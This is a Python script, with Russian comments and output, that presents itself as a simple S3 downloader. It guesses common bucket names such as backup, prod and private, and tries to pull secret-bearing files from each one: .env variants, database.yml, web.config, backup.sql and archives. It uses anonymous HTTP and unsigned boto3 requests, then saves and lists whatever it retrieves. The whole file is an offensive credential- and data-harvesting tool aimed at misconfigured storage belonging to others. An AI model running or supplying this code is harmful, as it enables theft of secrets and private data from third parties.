#!/usr/bin/env python3
"""
Простой скачиватель S3 файлов без прогресс-бара
"""

import os
import requests
import boto3
from botocore.config import Config
from botocore.exceptions import NoCredentialsError, ClientError
from pathlib import Path
import time

def download_file(bucket_name, file_key, output_dir):
    """Скачивание одного файла"""
    print(f"[*] Пробую скачать: {bucket_name}/{file_key}")
    
    # Создаем папку для бакета
    bucket_dir = Path(output_dir) / bucket_name
    bucket_dir.mkdir(parents=True, exist_ok=True)
    
    # Пробуем разные способы
    urls_to_try = [
        f"https://{bucket_name}.s3.amazonaws.com/{file_key}",
        f"https://s3.amazonaws.com/{bucket_name}/{file_key}",
    ]
    
    # Способ 1: Прямые HTTP запросы
    for url in urls_to_try:
        try:
            print(f"    Пробую URL: {url}")
            response = requests.get(url, timeout=5)
            if response.status_code == 200:
                file_path = bucket_dir / file_key
                with open(file_path, 'wb') as f:
                    f.write(response.content)
                print(f"    ✅ УСПЕХ! Скачан: {file_path} ({len(response.content)} байт)")
                return True
            else:
                print(f"    ❌ Код ответа: {response.status_code}")
        except Exception as e:
            print(f"    ❌ Ошибка HTTP: {e}")
    
    # Способ 2: Boto3 без credentials (публичные бакеты)
    try:
        print(f"    Пробую boto3 без credentials...")
        s3 = boto3.client('s3', config=Config(signature_version=boto3.session.UNSIGNED))
        response = s3.get_object(Bucket=bucket_name, Key=file_key)
        
        file_path = bucket_dir / file_key
        with open(file_path, 'wb') as f:
            f.write(response['Body'].read())
        
        print(f"    ✅ УСПЕХ через boto3! Скачан: {file_path}")
        return True
        
    except Exception as e:
        print(f"    ❌ Ошибка boto3: {e}")
    
    print(f"    ❌ Файл недоступен: {bucket_name}/{file_key}")
    return False

def main():
    print("=" * 60)
    print("🚀 ПРОСТОЙ S3 СКАЧИВАТЕЛЬ")
    print("=" * 60)
    
    # Список файлов для поиска
    target_files = [
        '.env', '.env.local', '.env.production', '.env.development',
        'config.json', 'config.xml', 'config.yml', 'config.yaml',
        'settings.json', 'settings.xml', 'app.config', 'web.config',
        'database.yml', 'database.json', 'backup.zip', 'backup.tar.gz', 'backup.sql'
    ]
    
    # Список популярных имен бакетов
    bucket_names = [
        'backup', 'backups', 'config', 'configs', 'data', 'files',
        'uploads', 'assets', 'static', 'public', 'private',
        'dev', 'test', 'staging', 'prod', 'production'
    ]
    
    output_dir = './downloaded_files'
    Path(output_dir).mkdir(exist_ok=True)
    
    successful_downloads = 0
    total_attempts = 0
    
    print(f"[*] Ищу {len(target_files)} типов файлов в {len(bucket_names)} бакетах")
    print(f"[*] Результаты будут сохранены в: {output_dir}")
    print("-" * 60)
    
    for bucket in bucket_names:
        print(f"\n🗂️  ПРОВЕРЯЮ БАКЕТ: {bucket}")
        for file_key in target_files:
            total_attempts += 1
            if download_file(bucket, file_key, output_dir):
                successful_downloads += 1
            time.sleep(0.1)  # Небольшая пауза между запросами
    
    print("\n" + "=" * 60)
    print("📊 ИТОГОВЫЙ ОТЧЕТ")
    print("=" * 60)
    print(f"Всего попыток: {total_attempts}")
    print(f"Успешно скачано: {successful_downloads}")
    print(f"Процент успеха: {(successful_downloads/total_attempts*100):.1f}%")
    print(f"Файлы сохранены в: {os.path.abspath(output_dir)}")
    
    # Показываем что скачалось
    downloaded_dir = Path(output_dir)
    if downloaded_dir.exists():
        print("\n📁 СКАЧАННЫЕ ФАЙЛЫ:")
        for bucket_dir in downloaded_dir.iterdir():
            if bucket_dir.is_dir():
                files = list(bucket_dir.iterdir())
                if files:
                    print(f"  📂 {bucket_dir.name}/")
                    for file_path in files:
                        size = file_path.stat().st_size
                        print(f"    📄 {file_path.name} ({size} байт)")

if __name__ == "__main__":
    main()
